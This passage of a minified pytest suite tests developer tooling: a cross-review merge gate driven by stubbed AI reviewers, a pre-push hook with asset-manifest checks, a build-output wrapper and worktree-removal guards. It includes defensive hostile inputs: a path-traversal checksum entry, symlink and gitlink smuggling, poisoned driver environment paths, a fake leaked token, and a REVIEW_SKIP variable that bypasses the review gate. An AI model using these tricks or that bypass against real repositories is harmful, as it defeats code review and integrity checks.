 primary=tmp_path/"code"/"skygame";primary.mkdir(parents=True);_run_ok(["git","-C",str(primary),"init","-q","-b","main"],env);_run_ok(["git","-C",str(primary),"config","user.email","t@example.com"],env);_run_ok(["git","-C",str(primary),"config","user.name","T"],env);(primary/"src.rs").write_text("fn main() {}\n");_run_ok(["git","-C",str(primary),"add","."],env);_run_ok(["git","-C",str(primary),"commit","-q","-m","init"],env);wt_dir=tmp_path/"orca-wt"/"feat-a";wt_dir.parent.mkdir(parents=True);_run_ok(["git","-C",str(primary),"worktree","add","-q","-b","feat/a",str(wt_dir),"main"],env);(wt_dir/"src.rs").write_text("fn main() { println!(\"ok\"); }\n");_run_ok(["git","-C",str(wt_dir),"add","src.rs"],env);_run_ok(["git","-C",str(wt_dir),"commit","-q","-m","feat a"],env);tree_oid=subprocess.run(["git","-C",str(wt_dir),"rev-parse","HEAD^{tree}"],env=env,capture_output=True,text=True,check=True,).stdout.strip();sys.path.insert(0,str(REPO/"lib"));import importlib;import wbconf as repo_wbconf;importlib.reload(repo_wbconf)
 def _check_auth()->bool:
  old_state=os.environ.get("FACTORIO_WB_STATE");os.environ["FACTORIO_WB_STATE"]=str(tmp_path/".local/share/factorio-workbench"/"state")
  try:return repo_wbconf.has_authorizing_code_review(str(primary),tree_oid,ttl_minutes=45.0)
  finally:
   if old_state is None:os.environ.pop("FACTORIO_WB_STATE",None)
   else:os.environ["FACTORIO_WB_STATE"]=old_state
 subprocess.run([cr,"--kind","visual","--goal","v","--image",str(cand_png),"--repo",str(wt_dir)],env=base_env,check=True,capture_output=True,);assert not _check_auth();subprocess.run([cr,"--kind","plan","--goal","p","--repo",str(wt_dir),"--diff","main...HEAD"],env=base_env,check=True,capture_output=True,);assert not _check_auth();subprocess.run([cr,"--kind","code","--goal","partial","--repo",str(wt_dir),"--file",str(wt_dir/"src.rs")],env=base_env,check=True,capture_output=True,);assert not _check_auth();(wt_dir/"src.rs").write_text("fn main() { /* dirty */ }\n");subprocess.run([cr,"--kind","code","--goal","dirty wt","--repo",str(wt_dir),"--diff","main...HEAD"],env=base_env,check=True,capture_output=True,);_run_ok(["git","-C",str(wt_dir),"checkout","--","src.rs"],env);assert not _check_auth();subprocess.run([cr,"--kind","code","--goal","r1 issues","--repo",str(wt_dir),"--diff","main...HEAD"],env=dict(base_env,W1_CODEX_MODE="issues_major"),check=True,capture_output=True,);assert not _check_auth();notes_f=tmp_path/"r1-notes.md";notes_f.write_text("Rejected minor item with evidence.\n");subprocess.run([cr,"--kind","code","--goal","r2 blocker","--repo",str(wt_dir),"--diff","main...HEAD","--round","2","--notes",str(notes_f)],env=dict(base_env,W1_CODEX_MODE="issues_blocker"),check=True,capture_output=True,);assert not _check_auth();subprocess.run([cr,"--kind","code","--goal","same fam","--repo",str(wt_dir),"--diff","main...HEAD","--author-family","gemini","--reviewer","antigravity"],env=base_env,check=True,capture_output=True,);assert not _check_auth();subprocess.run([cr,"--kind","code","--goal","r2 adjudicated","--repo",str(wt_dir),"--diff","main...HEAD","--round","2","--notes",str(notes_f)],env=dict(base_env,W1_CODEX_MODE="issues_major",W1_OPUS_MODE="ok"),check=True,capture_output=True,);_run_ok(["git","-C",str(primary),"merge","--ff-only","-q","feat/a"],env);assert _check_auth()is True
 if agy_log.exists():agy_log.unlink()
 r_q1=subprocess.run([cr,"--kind","doc","--goal","trigger opus 95h cap","--file",str(notes_f)],env=dict(base_env,W1_CODEX_MODE="ok",W1_OPUS_MODE="quota_95h"),capture_output=True,text=True,);assert r_q1.returncode==0;state_root=tmp_path/".local/share/factorio-workbench"/"state";cd_file=state_root/"quota-cooldowns.json";cd_lock=state_root/"quota-cooldowns.json.lock";assert cd_file.is_file()and cd_lock.is_file();cd_doc=json.loads(cd_file.read_text());pools=cd_doc.get("pools",cd_doc);assert "agy:claude_gpt" in pools;exp_95h=float(pools["agy:claude_gpt"]["expires_at"]);assert(95*3600)<(exp_95h-time.time())<=(96*3600);agy_log.unlink();r_q2=subprocess.run([cr,"--kind","doc","--goal","cached skip opus","--file",str(notes_f)],env=dict(base_env,W1_CODEX_MODE="ok",W1_OPUS_MODE="quota_95h"),capture_output=True,text=True,);assert r_q2.returncode==0;assert not agy_log.exists(),"opus should have been skipped from quota-cooldowns.json without spawning agy";r_q3=subprocess.run([cr,"--kind","doc","--goal","codex author uses agy gemini","--file",str(notes_f)],env=dict(base_env,CODEX_THREAD_ID="t-cdx",W1_GEMINI_MODE="ok",W1_OPUS_MODE="quota_95h"),capture_output=True,text=True,);assert r_q3.returncode==0,r_q3.stdout+r_q3.stderr;agy_calls=[json.loads(ln)for ln in agy_log.read_text().splitlines()if ln.strip()];assert len(agy_calls)==1 and "gemini" in agy_calls[0]["model"];r_q4=subprocess.run([cr,"--kind","doc","--goal","codex clock cap","--file",str(notes_f),"--reviewer","codex"],env=dict(base_env,W1_CODEX_MODE="quota_clock"),capture_output=True,text=True,);assert r_q4.returncode==4;pools2=json.loads(cd_file.read_text()).get("pools",{});assert "codex:chatgpt" in pools2;assert 60<(float(pools2["codex:chatgpt"]["expires_at"])-time.time())<=905;r_st=_run_t([wbs],base_env);assert r_st.returncode==0;assert "agy:claude_gpt" in r_st.stdout and "codex:chatgpt" in r_st.stdout;r_probe=subprocess.run([cr,"--probe-quota","--kind","doc","--goal","clear pools","--file",str(notes_f)],env=dict(base_env,W1_CODEX_MODE="ok",W1_OPUS_MODE="ok"),capture_output=True,text=True,);assert r_probe.returncode==0,r_probe.stdout+r_probe.stderr;pools_cleared=json.loads(cd_file.read_text()).get("pools",{});assert "agy:claude_gpt" not in pools_cleared and "codex:chatgpt" not in pools_cleared
def test_w2_pre_push_hook_chaining_review_gate_and_committed_tree_manifests(tmp_path:Path):
 import hashlib;env=_env(tmp_path);_inst_ok(env);cr=_lbin(tmp_path,"cross-review");pre_push_bin=_lbin(tmp_path,"wb-git-pre-push");verify_bin=_lbin(tmp_path,"wb-verify");assert Path(pre_push_bin).is_file(),"bin/wb-git-pre-push not installed";assert Path(verify_bin).is_file(),"bin/wb-verify not installed";_stub(tmp_path/".local/bin"/"codex","#!/bin/sh\ncat >/dev/null\necho 'Verdict: OK\nClean.'\n",);_stub(tmp_path/".local/bin"/"agy",AGY_STUB)
 def _init_repo_pair(name:str,custom_hooks_dir:Path|None=None):
  bare=tmp_path/f"{name}-origin.git";repo=tmp_path/"code"/name;repo.mkdir(parents=True);_run_ok(["git","init","-q","--bare","-b","main",str(bare)],env);_run_ok(["git","-C",str(repo),"init","-q","-b","main"],env);_run_ok(["git","-C",str(repo),"config","user.email","t@example.com"],env);_run_ok(["git","-C",str(repo),"config","user.name","T"],env);_run_ok(["git","-C",str(repo),"remote","add","origin",str(bare)],env)
  if custom_hooks_dir is not None:custom_hooks_dir.mkdir(parents=True,exist_ok=True);subprocess.run(["git","-C",str(repo),"config","core.hooksPath",str(custom_hooks_dir)],env=env,check=True,)
  (repo/"lib.rs").write_text("pub fn v() -> u32 { 1 }\n");_run_ok(["git","-C",str(repo),"add","."],env);_run_ok(["git","-C",str(repo),"commit","-q","-m","seed"],env);subprocess.run(["git","-C",str(repo),"push","-q","-u","origin","main"],env=dict(env,REVIEW_SKIP="seed"),check=True,);return repo,bare
 custom_hooks=tmp_path/"custom-git-hooks";repo,_bare=_init_repo_pair("litho",custom_hooks_dir=custom_hooks);chain_log=tmp_path/"chained-hook.json";_stub(custom_hooks/"pre-push",NL.join(["#!/usr/bin/env python3","import json, os, sys","stdin_data = sys.stdin.read()","log = os.environ.get('CHAIN_LOG')","if log:","    open(log, 'w', encoding='utf-8').write(json.dumps({'argv': sys.argv[1:], 'stdin': stdin_data}))","sys.exit(int(os.environ.get('CHAIN_EXIT', '0')))","",]),)
 for _ in range(2):ri=_run_t([pre_push_bin,"install","--repo",str(repo)],env);assert ri.returncode==0,ri.stdout+ri.stderr
 wt=tmp_path/"orca-wt"/"r33-ramp";wt.parent.mkdir(parents=True,exist_ok=True);_run_ok(["git","-C",str(repo),"worktree","add","-q","-b","topic/ramp",str(wt),"main"],env);(wt/"lib.rs").write_text("pub fn v() -> u32 { 2 }\n");_run_ok(["git","-C",str(wt),"add","lib.rs"],env);_run_ok(["git","-C",str(wt),"commit","-q","-m","bump v"],env);p_unrev=subprocess.run(["git","-C",str(wt),"push","origin","topic/ramp:main"],env=dict(env,CHAIN_LOG=str(chain_log)),capture_output=True,text=True,);assert p_unrev.returncode!=0;assert "cross-review" in(p_unrev.stderr+p_unrev.stdout);p_feat=subprocess.run(["git","-C",str(wt),"push","origin","topic/ramp:refs/heads/topic/ramp"],env=dict(env,CHAIN_LOG=str(chain_log)),capture_output=True,text=True,);assert p_feat.returncode==0,p_feat.stderr;chained_payload=json.loads(chain_log.read_text());assert chained_payload["argv"][0]=="origin";assert "refs/heads/topic/ramp" in chained_payload["stdin"];p_chain_fail=subprocess.run(["git","-C",str(wt),"push","origin",":refs/heads/topic/ramp"],env=dict(env,CHAIN_LOG=str(chain_log),CHAIN_EXIT="7"),capture_output=True,text=True,);assert p_chain_fail.returncode!=0;rcr=subprocess.run([cr,"--kind","code","--goal","bump v","--repo",str(wt),"--diff","main...HEAD"],env=env,capture_output=True,text=True,);assert rcr.returncode==0,rcr.stderr;_run_ok(["git","-C",str(repo),"merge","--ff-only","-q","topic/ramp"],env);chain_log.unlink(missing_ok=True);p_ff=subprocess.run(["git","-C",str(repo),"push","origin","topic/ramp:refs/heads/topic/ramp-v2","main:refs/heads/main"],env=dict(env,CHAIN_LOG=str(chain_log)),capture_output=True,text=True,);assert p_ff.returncode==0,p_ff.stderr+p_ff.stdout;chained_multi=json.loads(chain_log.read_text());assert len([ln for ln in chained_multi["stdin"].splitlines()if ln.strip()])==2;vault=tmp_path/"vault";vbare=tmp_path/"vault-origin.git";_run_ok(["git","init","-q","--bare","-b","main",str(vbare)],env);_run_ok(["git","-C",str(vault),"init","-q","-b","main"],env);_run_ok(["git","-C",str(vault),"config","user.email","t@example.com"],env);_run_ok(["git","-C",str(vault),"config","user.name","T"],env);_run_ok(["git","-C",str(vault),"remote","add","origin",str(vbare)],env);(vault/"SHA256SUMS.pinned").write_text("a"*64+"  missing_in_vault.bin\n");_run_ok(["git","-C",str(vault),"add","-A"],env);_run_ok(["git","-C",str(vault),"commit","-q","-m","vault note"],env);pv=_run_t(["git","-C",str(vault),"push","origin","main"],env);assert pv.returncode==0,pv.stderr;repo2,_bare2=_init_repo_pair("assets-game");(repo2/".gitignore").write_text("/assets/glb/*.glb\n");(repo2/"assets"/"glb").mkdir(parents=True);glb_bytes=b"glTF\x02\x00\x00\x00\x0c\x00\x00\x00";glb_hash=hashlib.sha256(glb_bytes).hexdigest();ignored_glb=repo2/"assets"/"glb"/"r29_step_ramp_belt.glb";ignored_glb.write_bytes(glb_bytes);(repo2/"assets"/"SHA256SUMS.pinned").write_text(f"{glb_hash}  glb/r29_step_ramp_belt.glb\n");_run_ok(["git","-C",str(repo2),"add",".gitignore","assets/SHA256SUMS.pinned"],env);_run_ok(["git","-C",str(repo2),"commit","-q","-m","add sums without glb"],env);p_ign=subprocess.run(["git","-C",str(repo2),"push","origin","main"],env=dict(env,REVIEW_SKIP="hotfix"),capture_output=True,text=True,)
 assert p_ign.returncode!=0;assert "r29_step_ramp_belt.glb" in(p_ign.stderr+p_ign.stdout);_run_ok(["git","-C",str(repo2),"add","-f","assets/glb/r29_step_ramp_belt.glb"],env);p_staged=subprocess.run(["git","-C",str(repo2),"push","origin","main"],env=dict(env,REVIEW_SKIP="hotfix"),capture_output=True,text=True,);assert p_staged.returncode!=0;_run_ok(["git","-C",str(repo2),"reset","-q","HEAD","assets/glb/r29_step_ramp_belt.glb"],env);ext_glb=tmp_path/"external.glb";ext_glb.write_bytes(glb_bytes);ignored_glb.unlink();ignored_glb.symlink_to(ext_glb);_run_ok(["git","-C",str(repo2),"add","-f","assets/glb/r29_step_ramp_belt.glb"],env);_run_ok(["git","-C",str(repo2),"commit","-q","-m","commit symlink glb"],env);p_sym=subprocess.run(["git","-C",str(repo2),"push","origin","main"],env=dict(env,REVIEW_SKIP="hotfix"),capture_output=True,text=True,);assert p_sym.returncode!=0 and "symlink" in(p_sym.stderr+p_sym.stdout).lower();sub_repo=tmp_path/"sub-glb";sub_repo.mkdir();_run_ok(["git","-C",str(sub_repo),"init","-q","-b","main"],env);_run_ok(["git","-C",str(sub_repo),"config","user.email","t@example.com"],env);_run_ok(["git","-C",str(sub_repo),"config","user.name","T"],env);(sub_repo/"x").write_text("x");_run_ok(["git","-C",str(sub_repo),"add","x"],env);_run_ok(["git","-C",str(sub_repo),"commit","-q","-m","sub"],env);sub_oid=subprocess.run(["git","-C",str(sub_repo),"rev-parse","HEAD"],capture_output=True,text=True,check=True).stdout.strip();ignored_glb.unlink();ignored_glb.write_bytes(glb_bytes);_run_ok(["git","-C",str(repo2),"rm","-q","--cached","assets/glb/r29_step_ramp_belt.glb"],env);_run_ok(["git","-C",str(repo2),"add","-f","assets/glb/r29_step_ramp_belt.glb"],env);subprocess.run(["git","-C",str(repo2),"update-index","--add","--cacheinfo",f"160000,{sub_oid},assets/glb/gitlink_mod.glb"],env=env,check=True,);(repo2/"assets"/"r33_glb_manifest.json").write_text(json.dumps({"assets":[{"path":"glb/gitlink_mod.glb"}]}));_run_ok(["git","-C",str(repo2),"add","assets/r33_glb_manifest.json"],env);_run_ok(["git","-C",str(repo2),"commit","-q","-m","add gitlink manifest"],env);p_gitlink=subprocess.run(["git","-C",str(repo2),"push","origin","main"],env=dict(env,REVIEW_SKIP="hotfix"),capture_output=True,text=True,)
 assert p_gitlink.returncode!=0 and "gitlink" in(p_gitlink.stderr+p_gitlink.stdout).lower();_run_ok(["git","-C",str(repo2),"update-index","--force-remove","assets/glb/gitlink_mod.glb"],env);(repo2/"assets"/"SHA256SUMS.pinned").write_text(f"{glb_hash}  ../lib.rs\n");(repo2/"assets"/"r33_glb_manifest.json").write_text(json.dumps({"files":["glb/r29_step_ramp_belt.glb"]}));_run_ok(["git","-C",str(repo2),"add","assets/SHA256SUMS.pinned","assets/r33_glb_manifest.json"],env);_run_ok(["git","-C",str(repo2),"commit","-q","-m","traversal sums"],env);p_trav=subprocess.run(["git","-C",str(repo2),"push","origin","main"],env=dict(env,REVIEW_SKIP="hotfix"),capture_output=True,text=True,);assert p_trav.returncode!=0;spaced_glb=repo2/"assets"/"glb"/"step ramp belt v2.glb";spaced_glb.write_bytes(glb_bytes);(repo2/"assets"/"SHA256SUMS.pinned").write_text(f"{glb_hash}  glb/r29_step_ramp_belt.glb\n{glb_hash} *glb/step ramp belt v2.glb\n",encoding="utf-8",);(repo2/"assets"/"r33_glb_manifest.json").write_text(json.dumps({"assets":[{"path":"glb/r29_step_ramp_belt.glb"},{"path":"glb/step ramp belt v2.glb"}]}),encoding="utf-8",);subprocess.run(["git","-C",str(repo2),"add","-f","assets/glb/step ramp belt v2.glb","assets/SHA256SUMS.pinned","assets/r33_glb_manifest.json"],env=env,check=True,);_run_ok(["git","-C",str(repo2),"commit","-q","-m","commit regular glbs"],env);rv=_run_t([verify_bin,"--repo",str(repo2)],env);assert rv.returncode==0,rv.stdout+rv.stderr;p_ok=subprocess.run(["git","-C",str(repo2),"push","origin","HEAD:main"],env=dict(env,REVIEW_SKIP="verified asset commit"),capture_output=True,text=True,);assert p_ok.returncode==0,p_ok.stderr+p_ok.stdout
def test_w3_wb_run_cargo_clippy_and_verified_bevy_adapters(tmp_path:Path):
 import time;env=_env(tmp_path);log_dir=tmp_path/"wb-logs";env["WB_LOG_DIR"]=str(log_dir);_inst_ok(env);wbrun=_lbin(tmp_path,"wb-run");hh=str(tmp_path/".local/share/factorio-workbench"/"hooks"/"helper-hint.sh");assert Path(wbrun).is_file(),"bin/wb-run not installed";cargo_stub=NL.join(["#!/usr/bin/env python3","import os, sys","sub = sys.argv[1] if len(sys.argv) > 1 else ''","mode = os.environ.get('W3_CARGO_MODE', 'fail_one')","for i in range(120):","    print(f'   Compiling crate_{i} v0.1.0')","if sub == 'clippy':","    print('warning: needless borrow\\n  --> crates/sim/src/lib.rs:42:9\\n   |\\n42 |     foo(&x);\\n   |         ^^')","    sys.exit(0)","for i in range(80):","    print(f'test sim::case_{i} ... ok')","if mode == 'green':","    print('\\ntest result: ok. 80 passed; 0 failed; 0 ignored; 0 measured; 0 filtered out; finished in 0.12s\\n')","    sys.exit(0)","print('test sim::panics ... FAILED')","print('\\nfailures:\\n\\n---- sim::panics stdout ----')","print(\"thread 'sim::panics' panicked at crates/sim/src/lib.rs:99:5:\\nassertion `left == right` failed: 7 != 8\")","print('\\nfailures:\\n    sim::panics\\n')","print('test result: FAILED. 80 passed; 1 failed; 0 ignored; 0 measured; 0 filtered out; finished in 0.15s')","sys.exit(101)","",])
 _stub(tmp_path/".local/bin"/"cargo",cargo_stub);r_fail=_run_t([wbrun,"cargo-test","--workspace"],env);assert r_fail.returncode==101;assert "Compiling crate_10" not in r_fail.stdout;assert "test sim::case_10 ... ok" not in r_fail.stdout;assert "assertion `left == right` failed: 7 != 8" in r_fail.stdout;assert "test result: FAILED. 80 passed; 1 failed" in r_fail.stdout;logs=list(log_dir.glob("*.log"));assert len(logs)>=1 and "Compiling crate_50" in logs[0].read_text();r_ok=_run_t([wbrun,"cargo-test","--workspace"],dict(env,W3_CARGO_MODE="green"));assert r_ok.returncode==0;assert "Compiling crate_" not in r_ok.stdout;assert "80 passed" in r_ok.stdout;r_clip=_run_t([wbrun,"clippy","--workspace"],env);assert r_clip.returncode==0;assert "needless borrow" in r_clip.stdout and "crates/sim/src/lib.rs:42:9" in r_clip.stdout;assert "Compiling crate_" not in r_clip.stdout;sleeper=tmp_path/"sleeper.py";pid_rec=tmp_path/"grandchild.pid";_stub(sleeper,NL.join(["#!/usr/bin/env python3","import subprocess, sys, time","p = subprocess.Popen(['python3', '-c', 'import time; time.sleep(30)'])",f"open({str(pid_rec)!r}, 'w').write(str(p.pid))","sys.stdout.flush()","time.sleep(30)","",]),);r_to=_run_t([wbrun,"bevy-lavapipe","--timeout","1","--",str(sleeper)],env);assert r_to.returncode==124;time.sleep(0.2);gpid=int(pid_rec.read_text().strip())
 try:
  os.kill(gpid,0);stat_p=Path(f"/proc/{gpid}/stat")
  if not(stat_p.exists()and ") Z " in stat_p.read_text(encoding="utf-8",errors="replace")):raise AssertionError(f"grandchild {gpid} leaked after wb-run timeout")
 except ProcessLookupError:pass
 bevy_stub=tmp_path/"fake-bevy";env_dump=tmp_path/"bevy-env.json";_stub(bevy_stub,NL.join(["#!/usr/bin/env python3","import json, os, sys","ALLOW = ('LP_NUM_THREADS', 'RUST_LOG', 'VK_ICD_FILENAMES', 'VK_DRIVER_FILES', 'LIBGL_ALWAYS_SOFTWARE', 'MESA_LOADER_DRIVER_OVERRIDE', 'WGPU_ADAPTER_NAME', 'WGPU_BACKEND', 'WGPU_POWER_PREFERENCE')","doc = {k: os.environ[k] for k in ALLOW if k in os.environ}","doc['has_synthetic_ci_secret'] = ('SYNTHETIC_CI_SECRET' in os.environ)",f"open({str(env_dump)!r}, 'w').write(json.dumps(doc))","mode = os.environ.get('W3_BEVY_ADAPTER', 'lavapipe')","if mode == 'lavapipe':","    print('\\x1b[32m INFO\\x1b[0m bevy_render::renderer: AdapterInfo { name: \"llvmpipe (LLVM 19.1.1, 256 bits)\", vendor: 65541, device: 0, device_type: Cpu, driver: \"llvmpipe\", driver_info: \"Mesa 24.2\", backend: Vulkan }')","    print('SMOKE_READY 60/60 pipelines')","elif mode == 'hw_nvidia':","    print('\\x1b[32m INFO\\x1b[0m bevy_render::renderer: AdapterInfo { name: \"NVIDIA RTX 2000 Ada Generation Laptop GPU\", vendor: 4318, device: 10424, device_type: DiscreteGpu, driver: \"NVIDIA\", driver_info: \"595.112.07\", backend: Vulkan }')","    print('FRAME_P95_MS=3.42')","elif mode == 'multi_enum_fallback':","    print('DEBUG wgpu_hal::vulkan: Enumerated candidate AdapterInfo { name: \"NVIDIA RTX 2000 Ada\", vendor: 4318, device: 10424, device_type: DiscreteGpu, driver: \"NVIDIA\", driver_info: \"595\", backend: Vulkan }')","    print('INFO bevy_render::renderer: AdapterInfo { name: \"llvmpipe (LLVM 19.1.1, 256 bits)\", vendor: 65541, device: 0, device_type: Cpu, driver: \"llvmpipe\", driver_info: \"Mesa\", backend: Vulkan }')","elif mode == 'silent':","    print('App exited without logging any adapter')","sys.exit(0)","",]),)
 polluted_env=dict(env,VK_ICD_FILENAMES="/poison/icd.json",VK_DRIVER_FILES="/poison/driver.json",LIBGL_ALWAYS_SOFTWARE="1",MESA_LOADER_DRIVER_OVERRIDE="zink",LP_NUM_THREADS="2",SYNTHETIC_CI_SECRET="ghp_synthetic_never_serialize_to_tmp_99",);r_csec=_run_t([wbrun,"cargo-test","--workspace"],dict(polluted_env,W3_CARGO_MODE="green"));assert r_csec.returncode==0;r_lvp=subprocess.run([wbrun,"bevy-lavapipe","--",str(bevy_stub)],env=dict(polluted_env,W3_BEVY_ADAPTER="lavapipe"),capture_output=True,text=True,);assert r_lvp.returncode==0,r_lvp.stdout+r_lvp.stderr;assert "[CPU-LAVAPIPE: VERIFIED - functional/CI only, invalid for GPU ms budgets]" in r_lvp.stdout;raw_env_dump=env_dump.read_text();seen_lvp_env=json.loads(raw_env_dump);assert seen_lvp_env["has_synthetic_ci_secret"]is True
 expected_nproc=str(len(os.sched_getaffinity(0))if hasattr(os,"sched_getaffinity")else(os.cpu_count()or 1));assert seen_lvp_env["LP_NUM_THREADS"]==expected_nproc;assert "MESA_LOADER_DRIVER_OVERRIDE" not in seen_lvp_env;assert "/poison/icd.json" not in seen_lvp_env.get("VK_ICD_FILENAMES","");r_lvp_hw=subprocess.run([wbrun,"bevy-lavapipe","--",str(bevy_stub)],env=dict(polluted_env,W3_BEVY_ADAPTER="hw_nvidia"),capture_output=True,text=True,);assert r_lvp_hw.returncode==2;r_vk_ok=subprocess.run([wbrun,"bevy-vulkan","--",str(bevy_stub)],env=dict(polluted_env,W3_BEVY_ADAPTER="hw_nvidia"),capture_output=True,text=True,);assert r_vk_ok.returncode==0,r_vk_ok.stdout+r_vk_ok.stderr;assert "[HW-VULKAN: VERIFIED NVIDIA RTX 2000 Ada Generation Laptop GPU]" in r_vk_ok.stdout;seen_vk_env=json.loads(env_dump.read_text())
 for cleared_k in("VK_ICD_FILENAMES","VK_DRIVER_FILES","LIBGL_ALWAYS_SOFTWARE","MESA_LOADER_DRIVER_OVERRIDE"):assert cleared_k not in seen_vk_env,f"{cleared_k} leaked into bevy-vulkan"
 for lf_w3 in list(log_dir.glob("*.log")):lf_txt=lf_w3.read_text();assert "SYNTHETIC_CI_SECRET" not in lf_txt and "ghp_synthetic_never_serialize" not in lf_txt,lf_w3
 r_vk_fb=subprocess.run([wbrun,"bevy-vulkan","--",str(bevy_stub)],env=dict(polluted_env,W3_BEVY_ADAPTER="multi_enum_fallback"),capture_output=True,text=True,);assert r_vk_fb.returncode==2;assert "[UNVERIFIED-ADAPTER]" in(r_vk_fb.stdout+r_vk_fb.stderr);r_vk_silent=subprocess.run([wbrun,"bevy-vulkan","--",str(bevy_stub)],env=dict(polluted_env,W3_BEVY_ADAPTER="silent"),capture_output=True,text=True,);assert r_vk_silent.returncode==2;assert "[UNVERIFIED-ADAPTER]" in(r_vk_silent.stdout+r_vk_silent.stderr);h_raw=subprocess.run([hh],input=json.dumps({"session_id":"w3-h1","tool_name":"Bash","tool_input":{"command":"cargo test --workspace"}}),env=env,capture_output=True,text=True,);assert "wb-run" in json.loads(h_raw.stdout)["hookSpecificOutput"]["additionalContext"];h_wrapped=subprocess.run([hh],input=json.dumps({"session_id":"w3-h2","tool_name":"Bash","tool_input":{"command":"wb-run cargo-test --workspace"}}),env=env,capture_output=True,text=True,);assert h_wrapped.stdout==""
def test_w4_orca_path_guard_wb_rm_worktree_and_wb_archive_lab(tmp_path:Path):
 import hashlib;env=_env(tmp_path);_inst_ok(env);rm_wt_bin=_lbin(tmp_path,"wb-rm-worktree");arch_bin=_lbin(tmp_path,"wb-archive-lab");wt_bin=_lbin(tmp_path,"wt");wbs_bin=_lbin(tmp_path,"wb-status");hh=str(tmp_path/".local/share/factorio-workbench"/"hooks"/"helper-hint.sh");assert Path(rm_wt_bin).is_file(),"bin/wb-rm-worktree not installed";assert Path(arch_bin).is_file(),"bin/wb-archive-lab not installed";early_bin=tmp_path/"early-bin";late_bin=tmp_path/"late-bin";early_bin.mkdir();late_bin.mkdir();_stub(early_bin/"orca","#!/bin/sh\necho 'GNOME Orca screen reader 46.0'\n");_stub(late_bin/"orca-ide","#!/bin/sh\nif [ \"$1\" = --help ]; then echo 'orca worktree agent-context'; " "elif [ \"$1\" = --version ]; then echo '1.4.312'; " "else echo '{\"ok\":true,\"result\":{\"worktrees\":[]}}'; fi\n",);shadow_env=dict(env,PATH=f"{early_bin}:{late_bin}:{env['PATH']}");r_chk=_run_t([str(REPO/"install.sh"),"check"],shadow_env);assert "[WARN] orca" in r_chk.stdout and "screen reader" in r_chk.stdout.lower(),r_chk.stdout;r_wbs=_run_t([wbs_bin],shadow_env);assert "screen reader" in r_wbs.stdout.lower()or "orca:WARN" in r_wbs.stdout,r_wbs.stdout;h_rm=subprocess.run([hh],input=json.dumps({"session_id":"w4-h1","tool_name":"Bash","tool_input":{"command":"orca worktree rm --worktree id:abc --delete-branch"}}),env=env,capture_output=True,text=True,);assert "wb-rm-worktree" in json.loads(h_rm.stdout)["hookSpecificOutput"]["additionalContext"];primary=tmp_path/"code"/"skyfoundry";primary.mkdir(parents=True);_run_ok(["git","-C",str(primary),"init","-q","-b","main"],env);_run_ok(["git","-C",str(primary),"config","user.email","t@example.com"],env);_run_ok(["git","-C",str(primary),"config","user.name","T"],env);(primary/".gitignore").write_text("/dist/\n/release/\n");(primary/"main.rs").write_text("fn main() {}\n");_run_ok(["git","-C",str(primary),"add","."],env);_run_ok(["git","-C",str(primary),"commit","-q","-m","init"],env);r_wtc=subprocess.run([wt_bin,"create",str(primary),"pkg-build"],env=env,capture_output=True,text=True,check=True);wt_path=Path(r_wtc.stdout.strip());assert wt_path.is_dir();pkg_bytes=b"LINUX64_RELEASE_TAR_GZ_PAYLOAD_V1";pkg_sha=hashlib.sha256(pkg_bytes).hexdigest();(wt_path/"dist").mkdir();(wt_path/"dist"/"Skyfoundry-linux64.tar.gz").write_bytes(pkg_bytes);r_blk1=_run_t([rm_wt_bin,"pkg-build","--delete-branch"],env);assert r_blk1.returncode!=0;assert "Skyfoundry-linux64.tar.gz" in(r_blk1.stderr+r_blk1.stdout);assert wt_path.is_dir();inside_dst=wt_path/"backup";r_in=_run_t([rm_wt_bin,"pkg-build","--preserve-dist",str(inside_dst)],env);assert r_in.returncode!=0 and wt_path.is_dir();sym_to_wt=tmp_path/"sym-into-wt";sym_to_wt.symlink_to(wt_path);r_sym_in=subprocess.run([rm_wt_bin,"pkg-build","--preserve-dist",str(sym_to_wt/"saved")],env=env,capture_output=True,text=True,);assert r_sym_in.returncode!=0 and wt_path.is_dir();conflict_dst=tmp_path/"preserve-conflict";(conflict_dst/"dist").mkdir(parents=True);(conflict_dst/"dist"/"Skyfoundry-linux64.tar.gz").write_bytes(b"OLDER_DIFFERENT_BUILD");r_conf=subprocess.run([rm_wt_bin,"pkg-build","--preserve-dist",str(conflict_dst)],env=env,capture_output=True,text=True,)
 assert r_conf.returncode!=0 and wt_path.is_dir();assert(conflict_dst/"dist"/"Skyfoundry-linux64.tar.gz").read_bytes()==b"OLDER_DIFFERENT_BUILD";(primary/"dist").mkdir();(primary/"dist"/"Skyfoundry-linux64.tar.gz").write_bytes(b"STALE_PRIMARY_DIST");r_blk2=_run_t([rm_wt_bin,"pkg-build"],env);assert r_blk2.returncode!=0 and wt_path.is_dir();safe_dst=tmp_path/"preserved-artifacts";r_pres=subprocess.run([rm_wt_bin,"pkg-build","--preserve-dist",str(safe_dst),"--delete-branch"],env=env,capture_output=True,text=True,);assert r_pres.returncode==0,r_pres.stdout+r_pres.stderr;assert not wt_path.exists();copied_pkg=safe_dst/"dist"/"Skyfoundry-linux64.tar.gz";assert copied_pkg.is_file()and hashlib.sha256(copied_pkg.read_bytes()).hexdigest()==pkg_sha;r_wtc2=subprocess.run([wt_bin,"create",str(primary),"pkg-same"],env=env,capture_output=True,text=True,check=True);wt_path2=Path(r_wtc2.stdout.strip());(primary/"dist"/"Skyfoundry-linux64.tar.gz").write_bytes(pkg_bytes);(wt_path2/"dist").mkdir();(wt_path2/"dist"/"Skyfoundry-linux64.tar.gz").write_bytes(pkg_bytes);r_same=_run_t([rm_wt_bin,"pkg-same","--delete-branch"],env);assert r_same.returncode==0,r_same.stdout+r_same.stderr;assert not wt_path2.exists();lab_src=tmp_path/"ashbreak-lab";lab_src.mkdir();(lab_src/"ProductionSpec.md").write_text("# Spec\nLuma 